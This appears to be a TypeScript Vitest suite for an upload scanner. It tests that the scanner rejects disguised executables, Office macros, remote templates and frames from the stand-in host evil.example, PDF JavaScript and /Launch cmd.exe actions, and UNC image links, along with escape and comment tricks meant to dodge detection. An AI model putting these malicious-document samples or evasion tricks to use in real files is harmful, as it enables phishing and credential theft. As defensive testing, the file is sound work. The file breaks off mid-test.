import { describe, expect, it } from 'vitest'
import { inspectFile, parseChecksOff, REFUSED, UPLOAD_CHECKS } from '../../supabase/functions/_shared/file-inspection.ts'
import { relationshipTags } from '../../supabase/functions/_shared/file-inspection-reading.ts'

const text = (s: string) => Uint8Array.from(s, (c) => c.charCodeAt(0))
const join = (...parts: Uint8Array[]) => {
  const out = new Uint8Array(parts.reduce((sum, p) => sum + p.length, 0))
  let at = 0
  for (const part of parts) {
    out.set(part, at)
    at += part.length
  }
  return out
}
const le = (value: number, bytes: number) => Uint8Array.from({ length: bytes }, (_, i) => (value >>> (8 * i)) & 0xff)
const pack = async (content: string, format: 'deflate' | 'deflate-raw') =>
  new Uint8Array(await new Response(new Blob([content]).stream().pipeThrough(new CompressionStream(format))).arrayBuffer())

/** A small zip: each file stored as it is, or deflated when `packed`. */
async function zip(files: Record<string, string>, packed = false): Promise<Uint8Array> {
  const local: Uint8Array[] = []
  const directory: Uint8Array[] = []
  let offset = 0
  for (const [name, content] of Object.entries(files)) {
    const data = packed ? await pack(content, 'deflate-raw') : text(content)
    const method = packed ? 8 : 0
    const header = join(text('PK\x03\x04'), le(20, 2), le(0, 2), le(method, 2), le(0, 8), le(data.length, 4), le(content.length, 4), le(name.length, 2), le(0, 2), text(name))
    local.push(header, data)
    directory.push(
      join(text('PK\x01\x02'), le(20, 2), le(20, 2), le(0, 2), le(method, 2), le(0, 8), le(data.length, 4), le(content.length, 4), le(name.length, 2), le(0, 12), le(offset, 4), text(name)),
    )
    offset += header.length + data.length
  }
  const dir = join(...directory)
  const count = Object.keys(files).length
  return join(...local, dir, text('PK\x05\x06'), le(0, 4), le(count, 2), le(count, 2), le(dir.length, 4), le(offset, 4), le(0, 2))
}

const DOCX = { '[Content_Types].xml': '<Types/>', 'word/document.xml': '<w:document/>' }
const OLE_HEADER = Uint8Array.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1])
const utf16 = (s: string) => Uint8Array.from([...s].flatMap((c) => [c.charCodeAt(0), 0]))

/**
 * A small file in the older Office container, as .doc, .xls, .ppt and .msg are:
 * storages and streams by path ('Macros/VBA/dir'). Streams under 4096 bytes are
 * packed into the small-stream area in 64-byte pieces, as real files have them.
 */
function cfb(streams: Record<string, Uint8Array | string>): Uint8Array {
  const END = 0xfffffffe
  const FREE = 0xffffffff
  const entries = [{ name: 'Root Entry', type: 5, data: new Uint8Array(0) as Uint8Array, children: [] as number[], start: END, size: 0 }]
  for (const [path, content] of Object.entries(streams)) {
    let at = 0
    const names = path.split('/')
    names.forEach((name, i) => {
      const last = i === names.length - 1
      let id = entries[at].children.find((c) => entries[c].name === name)
      if (id === undefined) {
        const data = last ? (typeof content === 'string' ? text(content) : content) : new Uint8Array(0)
        id = entries.push({ name, type: last ? 2 : 1, data, children: [], start: END, size: data.length }) - 1
        entries[at].children.push(id)
      }
      at = id
    })
  }
  const padded = (data: Uint8Array, to: number) => {
    const out = new Uint8Array(Math.ceil(data.length / to) * to)
    out.set(data)
    return out
  }
  // The small streams, one after another, and the table that chains their pieces.
  const smallTable: number[] = []
  const smallData: Uint8Array[] = []
  for (const entry of entries.filter((e) => e.type === 2 && e.size > 0 && e.size < 4096)) {
    const pieces = Math.ceil(entry.size / 64)
    entry.start = smallTable.length
    for (let i = 0; i < pieces; i++) smallTable.push(i === pieces - 1 ? END : entry.start + i + 1)
    smallData.push(padded(entry.data, 64))
  }
  const container = join(...smallData)
  // Sector 0 is the table of chains; the rest are handed out in order.
  const table: number[] = [0xfffffffd]
  const sectors = new Map<number, Uint8Array>()
  const place = (data: Uint8Array) => {
    const count = Math.ceil(data.length / 512)
    const start = table.length
    const whole = padded(data, 512)
    for (let i = 0; i < count; i++) {
      table.push(i === count - 1 ? END : start + i + 1)
      sectors.set(start + i, whole.subarray(i * 512, (i + 1) * 512))
    }
    return count > 0 ? start : END
  }
  const directoryStart = place(new Uint8Array(Math.ceil(entries.length / 4) * 512))
  const smallTableStart = place(join(...smallTable.map((n) => le(n, 4))))
  entries[0].start = place(container)
  entries[0].size = container.length
  for (const entry of entries.filter((e) => e.type === 2 && e.size >= 4096)) entry.start = place(entry.data)
  if (table.length > 128) throw new Error('too big for this small builder')

  const directory = join(...entries.map((entry, id) => {
    const parent = entries.find((e) => e.children.includes(id))
    const after = parent ? parent.children[parent.children.indexOf(id) + 1] : undefined
    const name = new Uint8Array(64)
    name.set(utf16(entry.name))
    return join(name, le((entry.name.length + 1) * 2, 2), Uint8Array.from([entry.type, 1]), le(FREE, 4), le(after ?? FREE, 4),
      le(entry.children[0] ?? FREE, 4), new Uint8Array(36), le(entry.start, 4), le(entry.size, 4), le(0, 4))
  }))
  padded(directory, 512).forEach((byte, i) => { sectors.get(directoryStart + Math.floor(i / 512))![i % 512] = byte })

  const header = join(OLE_HEADER, new Uint8Array(16), le(0x3e, 2), le(3, 2), le(0xfffe, 2), le(9, 2), le(6, 2), new Uint8Array(6),
    le(0, 4), le(1, 4), le(directoryStart, 4), le(0, 4), le(4096, 4), le(smallTableStart, 4), le(Math.ceil(smallTable.length / 128), 4),
    le(END, 4), le(0, 4), le(0, 4), ...Array.from({ length: 108 }, () => le(FREE, 4)))
  const fat = padded(join(...table.map((n) => le(n, 4)), ...Array.from({ length: 128 - table.length }, () => le(FREE, 4))), 512)
  return join(header, fat, ...Array.from({ length: table.length - 1 }, (_, i) => sectors.get(i + 1)!))
}
const pdf = (body: string) => text(`%PDF-1.7\n${body}\n%%EOF`)

describe('a file has to be what its name says', () => {
  it('takes real files of each kind', async () => {
    expect(await inspectFile(pdf('1 0 obj\n<< /Type /Catalog /OpenAction [3 0 R /Fit] >>\nendobj'), 'a.pdf')).toBeNull()
    expect(await inspectFile(await zip(DOCX), 'a.docx')).toBeNull()
    expect(await inspectFile(await zip({ mimetype: 'application/vnd.oasis.opendocument.text', 'content.xml': '<x/>' }), 'a.odt')).toBeNull()
    expect(await inspectFile(cfb({ WordDocument: '\0'.repeat(64) + 'plain old document' }), 'a.doc')).toBeNull()
    expect(await inspectFile(Uint8Array.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 1, 2]), 'a.png')).toBeNull()
    expect(await inspectFile(Uint8Array.from([0xff, 0xd8, 0xff, 0xe0]), 'a.jpg')).toBeNull()
    expect(await inspectFile(text('GIF89a...'), 'a.gif')).toBeNull()
    expect(await inspectFile(text('RIFF\x10\x00\x00\x00WEBPVP8 '), 'a.webp')).toBeNull()
    expect(await inspectFile(text('II*\x00rest'), 'a.tiff')).toBeNull()
    expect(await inspectFile(text('{\\rtf1\\ansi Hello}'), 'a.rtf')).toBeNull()
    expect(await inspectFile(text('<mxfile host="app.diagrams.net"><diagram/></mxfile>'), 'a.drawio')).toBeNull()
    expect(await inspectFile(text('Received: from mail\r\nSubject: Scope\r\n\r\nHello'), 'a.eml')).toBeNull()
    expect(await inspectFile(text('name,amount\nAcme,10\n'), 'a.csv')).toBeNull()
    expect(await inspectFile(text('{"a":1}'), 'a.json')).toBeNull()
  })

  it('refuses a program wearing a document name', async () => {
    const program = text('MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00')
    for (const name of ['invoice.pdf', 'scope.docx', 'old.doc', 'photo.png', 'photo.jpg', 'notes.txt', 'plan.drawio', 'mail.eml', 'letter.rtf']) {
      expect(await inspectFile(program, name)).toBe(REFUSED.mismatch)
    }
  })

  it('refuses one kind of file named as another', async () => {
    expect(await inspectFile(await zip(DOCX), 'a.xlsx')).toBe(REFUSED.mismatch)
    expect(await inspectFile(await zip(DOCX), 'a.odt')).toBe(REFUSED.mismatch)
    expect(await inspectFile(pdf(''), 'a.png')).toBe(REFUSED.mismatch)
    // An old-style Word file under a new-style name.
    expect(await inspectFile(join(OLE_HEADER, text('plain old document')), 'a.docx')).toBe(REFUSED.mismatch)
  })

  it('refuses a name that ends in nothing allowed', async () => {
    expect(await inspectFile(text('hello'), 'setup.exe')).toBe(REFUSED.mismatch)
    expect(await inspectFile(text('hello'), 'README')).toBe(REFUSED.mismatch)
  })
})

describe('macros and programs inside Office files', () => {
  it('refuses a macro project, whatever the file is called', async () => {
    expect(await inspectFile(await zip({ ...DOCX, 'word/vbaProject.bin': 'x' }), 'a.docx')).toBe(REFUSED.macros)
    expect(await inspectFile(await zip({ '[Content_Types].xml': '', 'xl/workbook.xml': '', 'xl/vbaProject.bin': 'x' }), 'a.xlsx')).toBe(REFUSED.macros)
    expect(await inspectFile(cfb({ Workbook: 'x', '_VBA_PROJECT_CUR/VBA/_VBA_PROJECT': 'x' }), 'a.xls')).toBe(REFUSED.macros)
    expect(await inspectFile(await zip({ mimetype: 'x', 'content.xml': '', 'Basic/Standard/Module1.xml': '' }), 'a.ods')).toBe(REFUSED.macros)
  })

  it('does not mistake a document that only talks about macros', async () => {
    expect(await inspectFile(cfb({ WordDocument: utf16('How to record Macros in Word') }), 'a.doc')).toBeNull()
  })

  it('refuses a program tucked inside', async () => {
    expect(await inspectFile(await zip({ ...DOCX, 'word/embeddings/update.exe': 'MZ' }), 'a.docx')).toBe(REFUSED.program)
  })

  const withTemplate = (target: string, type = 'attachedTemplate') => ({
    ...DOCX,
    'word/_rels/settings.xml.rels': `<Relationships><Relationship Id="rId1" Type="http://x/${type}" Target="${target}" TargetMode="External"/></Relationships>`,
  })

  it('refuses a template fetched over a network', async () => {
    expect(await inspectFile(await zip(withTemplate('https://evil.example/t.dotm')), 'a.docx')).toBe(REFUSED.template)
    expect(await inspectFile(await zip(withTemplate('https://evil.example/t.dotm'), true), 'a.docx')).toBe(REFUSED.template)
    expect(await inspectFile(await zip(withTemplate('\\\\server\\share\\t.dotm')), 'a.docx')).toBe(REFUSED.template)
    expect(await inspectFile(await zip(withTemplate('file://server/share/t.dotm')), 'a.docx')).toBe(REFUSED.template)
  })

  it('refuses a program wrapped as a packaged object, and takes an embedded document', async () => {
    const wrapped = (name: string) => `\x01Ole10Native....${name}\0C:\\Temp\\${name}\0`
    expect(await inspectFile(await zip({ ...DOCX, 'word/embeddings/oleObject1.bin': wrapped('invoice.exe') }), 'a.docx')).toBe(REFUSED.program)
    expect(await inspectFile(await zip({ ...DOCX, 'word/embeddings/oleObject1.bin': wrapped('invoice.exe') }, true), 'a.docx')).toBe(REFUSED.program)
    expect(await inspectFile(await zip({ ...DOCX, 'word/embeddings/oleObject1.bin': wrapped('terms.pdf') }), 'a.docx')).toBeNull()
  })

  it('refuses an object, frame or sub-document fetched from elsewhere, wherever it is named', async () => {
    const rels = (type: string, target: string) => `<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/${type}" Target="${target}" TargetMode="External"/></Relationships>`
    expect(await inspectFile(await zip({ ...DOCX, 'word/_rels/document.xml.rels': rels('oleObject', 'mhtml:https://evil.example/x.html!x-usc:https://evil.example/x.html') }), 'a.docx')).toBe(REFUSED.template)
    expect(await inspectFile(await zip({ ...DOCX, 'word/_rels/document.xml.rels': rels('frame', 'https://evil.example/') }), 'a.docx')).toBe(REFUSED.template)
    expect(await inspectFile(await zip({ ...DOCX, 'word/_rels/document.xml.rels': rels('subDocument', '\\\\server\\share\\part.docx') }), 'a.docx')).toBe(REFUSED.template)
    // A link to a web page, and a picture kept on the web, fetch nothing harmful.
    expect(await inspectFile(await zip({ ...DOCX, 'word/_rels/document.xml.rels': rels('hyperlink', 'https://example.com/') }), 'a.docx')).toBeNull()
    expect(await inspectFile(await zip({ ...DOCX, 'word/_rels/document.xml.rels': rels('image', 'https://example.com/logo.png') }), 'a.docx')).toBeNull()
  })

  it("refuses a picture kept on another computer, which would be sent the reader's sign-in", async () => {
    const rels = (type: string, target: string, external = true) => `<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/${type}" Target="${target}"${external ? ' TargetMode="External"' : ''}/></Relationships>`
    const doc = async (part: string) => inspectFile(await zip({ ...DOCX, 'word/_rels/document.xml.rels': part }), 'a.docx')
    for (const target of ['\\\\server\\share\\x.png', '//server/share/x.png', 'file://server/share/x.png', 'file:///\\\\server\\share\\x.png', 'file:///%5C%5Cserver%5Cshare%5Cx.png']) {
      expect(await doc(rels('image', target)), target).toBe(REFUSED.template)
    }
    // On the author's own disk, inside the document, or only a link to click.
    expect(await doc(rels('image', 'file:///C:\\Users\\me\\x.png'))).toBeNull()
    expect(await doc(rels('image', 'media/image1.png', false))).toBeNull()
    expect(await doc(rels('hyperlink', '\\\\server\\share\\plan.docx'))).toBeNull()
    expect(await inspectFile(text('{\\rtf1{\\field{\\*\\fldinst INCLUDEPICTURE "\\\\\\\\\\\\\\\\server\\\\\\\\share\\\\\\\\x.png" \\\\d}}}'), 'a.rtf')).toBe(REFUSED.template)
    expect(await inspectFile(text('{\\rtf1{\\field{\\*\\fldinst INCLUDEPICTURE "C:\\\\\\\\me\\\\\\\\x.png"}}}'), 'a.rtf')).toBeNull()
  })

  it('refuses an email with a program attached', async () => {
    const eml = (attachment: string) => text(`Received: from mail\r\nSubject: Scope\r\nContent-Type: multipart/mixed; boundary=b\r\n\r\n--b\r\nContent-Disposition: attachment; ${attachment}\r\n\r\nAAAA\r\n--b--`)
    expect(await inspectFile(eml('filename="update.exe"'), 'a.eml')).toBe(REFUSED.program)
    expect(await inspectFile(eml('filename=run.vbs'), 'a.eml')).toBe(REFUSED.program)
    expect(await inspectFile(eml("filename*=UTF-8''update%2Eexe"), 'a.eml')).toBe(REFUSED.program)
    expect(await inspectFile(eml('filename="Statement of Work.pdf"'), 'a.eml')).toBeNull()
    const msg = (name: string) => cfb({ '__substg1.0_1000001F': utf16('See example.com'), '__attach_version1.0_#00000000/__substg1.0_3707001F': utf16(name) })
    expect(await inspectFile(msg('update.exe'), 'a.msg')).toBe(REFUSED.program)
    expect(await inspectFile(msg('Statement of Work.pdf'), 'a.msg')).toBeNull()
  })

  it("takes a template on the author's own disk, as most documents have", async () => {
    expect(await inspectFile(await zip(withTemplate('file:///C:\\Users\\me\\Templates\\Proposal.dotx')), 'a.docx')).toBeNull()
    expect(await inspectFile(await zip(withTemplate('Normal.dotm')), 'a.docx')).toBeNull()
    // A link to a web page is not a template.
    expect(await inspectFile(await zip(withTemplate('https://example.com/', 'hyperlink')), 'a.docx')).toBeNull()
  })

  it('takes a picture under another picture name', async () => {
    const png = Uint8Array.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0])
    expect(await inspectFile(png, 'photo.jpg')).toBeNull()
  })
})

describe('PDFs', () => {
  it('refuses one that runs a script or launches a program', async () => {
    expect(await inspectFile(pdf('2 0 obj\n<< /S /JavaScript /JS (app.alert(1)) >>\nendobj'), 'a.pdf')).toBe(REFUSED.pdfActive)
    expect(await inspectFile(pdf('2 0 obj\n<< /S /Launch /F (cmd.exe) >>\nendobj'), 'a.pdf')).toBe(REFUSED.pdfActive)
  })

  it('refuses one that carries other files or an XFA form', async () => {
    expect(await inspectFile(pdf('2 0 obj\n<< /Names << /EmbeddedFiles 3 0 R >> >>\nendobj'), 'a.pdf')).toBe(REFUSED.pdfFiles)
    expect(await inspectFile(pdf('2 0 obj\n<< /Type /EmbeddedFile /Length 0 >>\nendobj'), 'a.pdf')).toBe(REFUSED.pdfFiles)
    expect(await inspectFile(pdf('2 0 obj\n<< /AcroForm << /XFA 5 0 R >> >>\nendobj'), 'a.pdf')).toBe(REFUSED.pdfFiles)
    // Switched off on its own, apart from scripts.
    expect(await inspectFile(pdf('2 0 obj\n<< /AcroForm << /XFA 5 0 R >> >>\nendobj'), 'a.pdf', ['pdf_files'])).toBeNull()
  })

  it('opens packed objects whose kind is written in escapes', async () => {
    const packed = await pack('5 0 << /S /JavaScript /JS (x) >>', 'deflate')
    const file = join(text('%PDF-1.7\n4 0 obj\n<< /Type /Obj#53tm /N 1 /First 4 /Filter /Fl#61teDecode >>\nstream\n'), packed, text('\nendstream\nendobj\n%%EOF'))
    expect(await inspectFile(file, 'a.pdf')).toBe(REFUSED.pdfActive)
  })

  it('sees through a name written in escapes', async () => {
    expect(await inspectFile(pdf('2 0 obj\n<< /S /J#61vaScript >>\nendobj'), 'a.pdf')).toBe(REFUSED.pdfActive)
  })

  it('finds a script hidden in packed objects', async () => {
    const packed = await pack('5 0 << /S /JavaScript /JS (x) >>', 'deflate')
    const file = join(text('%PDF-1.7\n4 0 obj\n<< /Type /ObjStm /N 1 /First 4 /Filter /FlateDecode >>\nstream\n'), packed, text('\nendstream\nendobj\n%%EOF'))
    expect(await inspectFile(file, 'a.pdf')).toBe(REFUSED.pdfActive)
  })

  it('finds a script in packed objects whose filter is given as /F, which pdf.js reads as /Filter', async () => {
    const packed = await pack('5 0 << /S /JavaScript /JS (x) >>', 'deflate')
    const file = join(text('%PDF-1.7\n4 0 obj\n<< /Type /ObjStm /N 1 /First 4 /F /FlateDecode >>\nstream\n'), packed, text('\nendstream\nendobj\n%%EOF'))
    expect(await inspectFile(file, 'a.pdf')).toBe(REFUSED.pdfActive)
    // An annotation's flags and a file's name are /F too, and change nothing.
    const plain = join(text('%PDF-1.7\n3 0 obj\n<< /Type /Annot /F 4 >>\nendobj\n6 0 obj\n<< /Type /Filespec /F (a.pdf) >>\nendobj\n4 0 obj\n<< /Type /ObjStm /N 1 /First 4 /Filter /FlateDecode >>\nstream\n'),
      await pack('5 0 << /Type /Page >>', 'deflate'), text('\nendstream\nendobj\n%%EOF'))
    expect(await inspectFile(plain, 'a.pdf')).toBeNull()
  })

  it('refuses packed objects in Brotli, which pdf.js opens and this does not', async () => {
    const file = join(text('%PDF-1.7\n4 0 obj\n<< /Type /ObjStm /N 1 /First 4 /Filter /BrotliDecode >>\nstream\n'), Uint8Array.of(1, 2, 3, 4), text('\nendstream\nendobj\n%%EOF'))
    expect(await inspectFile(file, 'a.pdf')).toBe(REFUSED.unreadable)
  })

  it('takes packed objects with nothing wrong in them', async () => {
    const packed = await pack('5 0 << /Type /Page /Parent 2 0 R >>', 'deflate')
    const file = join(text('%PDF-1.7\n4 0 obj\n<< /Type /ObjStm /N 1 /First 4 /Filter /FlateDecode >>\nstream\r\n'), packed, text('\r\nendstream\nendobj\n%%EOF'))
    expect(await inspectFile(file, 'a.pdf')).toBeNull()
  })

  it('takes packed objects where the unpacker throws on bytes past the end, as Deno does', async () => {
    // Deno's unpacker gives nothing back when bytes follow the data; Node's gives what it read first.
    const { inflateSync } = await import('node:zlib')
    const real = globalThis.DecompressionStream
    class Strict {
      readable: ReadableStream<Uint8Array>
      writable: WritableStream<Uint8Array>
      constructor() {
        const parts: Uint8Array[] = []
        let done!: (value: Uint8Array | Error) => void
        const out = new Promise<Uint8Array | Error>((resolve) => { done = resolve })
        this.writable = new WritableStream({
          write: (chunk) => { parts.push(chunk) },
          close: () => {
            const data = Buffer.concat(parts)
            const { buffer, engine } = inflateSync(data, { info: true }) as unknown as { buffer: Buffer, engine: { bytesWritten: number } }
            done(engine.bytesWritten < data.length ? new Error('Junk found after end of compressed data.') : new Uint8Array(buffer))
          },
        })
        this.readable = new ReadableStream({
          pull: async (controller) => {
            const result = await out
            if (result instanceof Error) controller.error(result)
            else { controller.enqueue(result); controller.close() }
          },
        })
      }
    }
    globalThis.DecompressionStream = Strict as unknown as typeof DecompressionStream
    try {
      const clean = await pack('5 0 << /Type /Page /Parent 2 0 R >>', 'deflate')
      for (const eol of ['\n', '\r\n', '\r']) {
        const file = join(text('%PDF-1.7\n4 0 obj\n<< /Type /ObjStm /N 1 /First 4 /Filter /FlateDecode >>\nstream\n'), clean, text(`${eol}endstream\nendobj\n%%EOF`))
        expect(await inspectFile(file, 'a.pdf')).toBeNull()
      }
      const script = await pack('5 0 << /S /JavaScript /JS (x) >>', 'deflate')
      const file = join(text('%PDF-1.7\n4 0 obj\n<< /Type /ObjStm /N 1 /First 4 /Filter /FlateDecode >>\nstream\r\n'), script, text('\r\nendstream\nendobj\n%%EOF'))
      expect(await inspectFile(file, 'a.pdf')).toBe(REFUSED.pdfActive)
    } finally {
      globalThis.DecompressionStream = real
    }
  })

  it('does not read words in a link or a title as names', async () => {
    const link = pdf('5 0 obj\n<< /Type /Annot /Subtype /Link /A << /S /URI /URI (https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference) >> >>\nendobj')
    expect(await inspectFile(link, 'a.pdf')).toBeNull()
    const title = pdf('1 0 obj\n<< /Title (Skills: HTML/CSS/JS \\(and /Launch plan\\) (nested /XFA/ text)) /Subject (a/EmbeddedFiles/b) >>\nendobj')
    expect(await inspectFile(title, 'a.pdf')).toBeNull()
    // The same in a packed object stream.
    const packed = await pack('5 0 << /S /URI /URI (https://x.test/JavaScript/Launch) >>', 'deflate')
    const file = join(text('%PDF-1.7\n4 0 obj\n<< /Type /ObjStm /N 1 /First 4 /Filter /FlateDecode >>\nstream\n'), packed, text('\nendstream\nendobj\n%%EOF'))
    expect(await inspectFile(file, 'a.pdf')).toBeNull()
  })

  it('still finds a script that brackets try to hide', async () => {
    // A "(" in a comment opens no string.
    expect(await inspectFile(pdf('1 0 obj\n<< /S % (\n/JavaScript /JS 2 0 R % )\n>>\nendobj'), 'a.pdf')).toBe(REFUSED.pdfActive)
    // A bracket that never closes hides nothing.
    expect(await inspectFile(pdf('(\n1 0 obj\n<< /S /JavaScript /JS 2 0 R >>\nendobj'), 'a.pdf')).toBe(REFUSED.pdfActive)
    // Nor do brackets round a whole object, which a reader goes straight to.
    expect(await inspectFile(pdf('(\n1 0 obj\n<< /S /JavaScript /JS 2 0 R >>\nendobj\n)'), 'a.pdf')).toBe(REFUSED.pdfActive)
    expect(await inspectFile(pdf('1 0 obj\n(x) endobj (2 0 obj /Launch) '), 'a.pdf')).toBe(REFUSED.pdfActive)
    // A real script still counts, whatever strings sit beside it.
    expect(await inspectFile(pdf('1 0 obj\n<< /Title (a/b) /S /JavaScript /JS (app.alert\\(1\\)) >>\nendobj'), 'a.pdf')).toBe(REFUSED.pdfActive)
  })

  it('does not read image data as names', async () => {
    // "/JS " inside a picture's bytes is chance, not a script.
    const file = text('%PDF-1.7\n3 0 obj\n<< /Type /XObject /Subtype /Image >>\nstream\n\x01\x02/JS \x03/Launch \x04\nendstream\nendobj\n%%EOF')
    expect(await inspectFile(file, 'a.pdf')).toBeNull()
  })

  it('refuses a password-protected one, which cannot be checked', async () => {
    expect(await inspectFile(pdf('trailer\n<< /Root 1 0 R /Encrypt 9 0 R >>'), 'a.pdf')).toBe(REFUSED.locked)
    const file = join(text('%PDF-1.7\ntrailer << /Encrypt 9 0 R >>\n4 0 obj\n<< /Type /ObjStm /Filter /FlateDecode >>\nstream\n'), text('not zlib at all'), text('\nendstream\n%%EOF'))
    expect(await inspectFile(file, 'a.pdf')).toBe(REFUSED.locked)
  })

  it('refuses one cut off mid-stream', async () => {
    expect(await inspectFile(text('%PDF-1.7\n3 0 obj\n<< /Length 9 >>\nstream\nabc'), 'a.pdf')).toBe(REFUSED.unreadable)
  })
})

describe('rich text and plain text', () => {
  it('refuses rich text with an embedded object', async () => {
    expect(await inspectFile(text('{\\rtf1{\\object\\objemb{\\*\\objdata 0105000002}}}'), 'a.rtf')).toBe(REFUSED.rtfObject)
  })

  it('takes two-byte text, which is full of zero bytes', async () => {
    expect(await inspectFile(join(Uint8Array.from([0xff, 0xfe]), utf16('hello')), 'a.txt')).toBeNull()
  })
})

describe('password-protected files', () => {
  // A locked Office file is the old container with the locked one inside.
  const lockedDocx = cfb({ EncryptionInfo: '\x04\x00\x04\x00', EncryptedPackage: 'locked bytes' })
  const lockedPdf = pdf('trailer\n<< /Root 1 0 R /Encrypt 9 0 R >>')

  it('refuses a locked Office file as locked, not as the wrong kind', async () => {
    expect(await inspectFile(lockedDocx, 'a.docx')).toBe(REFUSED.locked)
    expect(await inspectFile(lockedDocx, 'a.xlsx')).toBe(REFUSED.locked)
  })

  it('lets them in unchecked once that check is switched off', async () => {
    expect(await inspectFile(lockedDocx, 'a.docx', ['locked'])).toBeNull()
    expect(await inspectFile(lockedPdf, 'a.pdf', ['locked'])).toBeNull()
  })
})

describe('switching checks off', () => {
  it('lets through only what the check switched off stood for', async () => {
    const macros = await zip({ ...DOCX, 'word/vbaProject.bin': 'x' })
    expect(await inspectFile(macros, 'a.docx', ['macros'])).toBeNull()
    expect(await inspectFile(macros, 'a.docx', ['pdf_scripts', 'locked'])).toBe(REFUSED.macros)
    const script = pdf('2 0 obj\n<< /S /JavaScript /JS (x) >>\nendobj')
    expect(await inspectFile(script, 'a.pdf', ['pdf_scripts'])).toBeNull()
    expect(await inspectFile(text('{\\rtf1{\\object\\objemb}}'), 'a.rtf', ['rtf_objects'])).toBeNull()
    expect(await inspectFile(text('MZ\x90\x00\x00\x00'), 'a.pdf', ['contents'])).toBeNull()
  })

  it('still refuses for whatever else is wrong and still checked', async () => {
    // Locked and scripted: letting locked files in does not let the script in.
    const both = pdf('2 0 obj\n<< /S /JavaScript >>\nendobj\ntrailer\n<< /Encrypt 9 0 R >>')
    expect(await inspectFile(both, 'a.pdf')).toBe(REFUSED.pdfActive)
    expect(await inspectFile(both, 'a.pdf', ['locked'])).toBe(REFUSED.pdfActive)
    expect(await inspectFile(both, 'a.pdf', ['pdf_scripts'])).toBe(REFUSED.locked)
    const macrosAndProgram = await zip({ ...DOCX, 'word/vbaProject.bin': 'x', 'word/a.exe': 'MZ' })
    expect(await inspectFile(macrosAndProgram, 'a.docx', ['macros'])).toBe(REFUSED.program)
  })

  it('gives every finding a check, and knows only its own checks', () => {
    expect(parseChecksOff(['locked', 'nonsense', 'macros', 'macros'])).toEqual(['macros', 'locked'])
    expect(parseChecksOff('locked')).toBeNull()
    expect(parseChecksOff([])).toEqual([])
    expect(new Set(UPLOAD_CHECKS).size).toBe(UPLOAD_CHECKS.length)
  })
})

describe('checks that could be walked around', () => {
  const rels = (tag: string) => ({ ...DOCX, 'word/_rels/settings.xml.rels': `<Relationships>${tag}</Relationships>` })
  const template = (target: string) => `<Relationship Id="rId1" Type="http://x/attachedTemplate" Target="${target}" TargetMode="External"/>`

  it('refuses a PDF script hidden behind a comment that says stream', async () => {
    const hidden = pdf('1 0 obj\n<< /Type /Catalog /OpenAction 2 0 R >>\nendobj\n%stream\n2 0 obj\n<< /S /JavaScript /JS (app.alert(1)) >>\nendobj\n%endstream')
    expect(await inspectFile(hidden, 'a.pdf')).toBe(REFUSED.pdfActive)
  })

  it('refuses a PDF script in objects placed between a made-up stream and endstream', async () => {
    const hidden = pdf('1 0 obj\n<< /Type /Catalog >>\nendobj\n% >>\nstream\n2 0 obj\n<< /S /JavaScript /JS (x) >>\nendobj\nendstream')
    expect(await inspectFile(hidden, 'a.pdf')).toBe(REFUSED.pdfActive)
  })

  it('opens packed PDF objects however far their dictionary is from the stream', async () => {
    const packed = await pack('5 0 << /S /JavaScript /JS (x) >>', 'deflate')
    const file = join(text(`%PDF-1.7\n4 0 obj\n<< /Type /ObjStm /N 1 /First 4 /Filter /FlateDecode${' '.repeat(9000)}>>\nstream\n`), packed, text('\nendstream\nendobj\n%%EOF'))
    expect(await inspectFile(file, 'a.pdf')).toBe(REFUSED.pdfActive)
  })

  it('opens packed PDF objects that do not say what they are', async () => {
    const packed = await pack('5 0 << /S /JavaScript /JS (x) >>', 'deflate')
    const file = join(text('%PDF-1.7\n4 0 obj\n<< /N 1 /First 4 /Filter /FlateDecode >>\nstream\n'), packed, text('\nendstream\nendobj\n%%EOF'))
    expect(await inspectFile(file, 'a.pdf')).toBe(REFUSED.pdfActive)
    // Not packed at all: read as they are, and fine when nothing is wrong in them.
    expect(await inspectFile(pdf('4 0 obj\n<< /Type /ObjStm /N 1 /First 4 >>\nstream\n5 0 << /S /JavaScript >>\nendstream\nendobj'), 'a.pdf')).toBe(REFUSED.pdfActive)
    expect(await inspectFile(pdf('4 0 obj\n<< /Type /ObjStm /N 1 /First 4 >>\nstream\n5 0 << /Type /Page >>\nendstream\nendobj'), 'a.pdf')).toBeNull()
  })

  it('still takes a PDF whose colour profile has /N and whose outline has /First', async () => {
    const file = pdf('2 0 obj\n<< /Type /Outlines /First 3 0 R >>\nendobj\n3 0 obj\n<< /N 3 /Filter /FlateDecode >>\nstream\n\x01\x02/JS \x03\nendstream\nendobj')
    expect(await inspectFile(file, 'a.pdf')).toBeNull()
  })

  it('refuses a template whose address is written in character references', async () => {
    expect(await inspectFile(await zip(rels(template('&#104;ttps://evil.example/t.dotm'))), 'a.docx')).toBe(REFUSED.template)
    expect(await inspectFile(await zip(rels(template('&#x68;ttp&#58;//evil.example/t.dotm'))), 'a.docx')).toBe(REFUSED.template)
    const kind = '<Relationship Id="rId1" Type="http://x/attachedTemplat&#101;" Target="https://evil.example/t.dotm" TargetMode="External"/>'
    expect(await inspectFile(await zip(rels(kind)), 'a.docx')).toBe(REFUSED.template)
  })

  it('refuses a template on a file share, however the address is written', async () => {
    expect(await inspectFile(await zip(rels(template('file://///server/share/t.dotm'))), 'a.docx')).toBe(REFUSED.template)
    expect(await inspectFile(await zip(rels(template('file:////server/share/t.dotm'))), 'a.docx')).toBe(REFUSED.template)
    expect(await inspectFile(await zip(rels(template('//server/share/t.dotm'))), 'a.docx')).toBe(REFUSED.template)
    expect(await inspectFile(await zip(rels(template(' ht\ttps://evil.example/t.dotm'))), 'a.docx')).toBe(REFUSED.template)
    // A drive on the author's own computer stays ordinary.
    expect(await inspectFile(await zip(rels(template('file:///C:/Users/me/Templates/Proposal.dotx'))), 'a.docx')).toBeNull()
    expect(await inspectFile(await zip(rels(template('file://localhost/C:/Templates/Proposal.dotx'))), 'a.docx')).toBeNull()
  })

  it('reads relationships written in two-byte text or with a prefix', async () => {
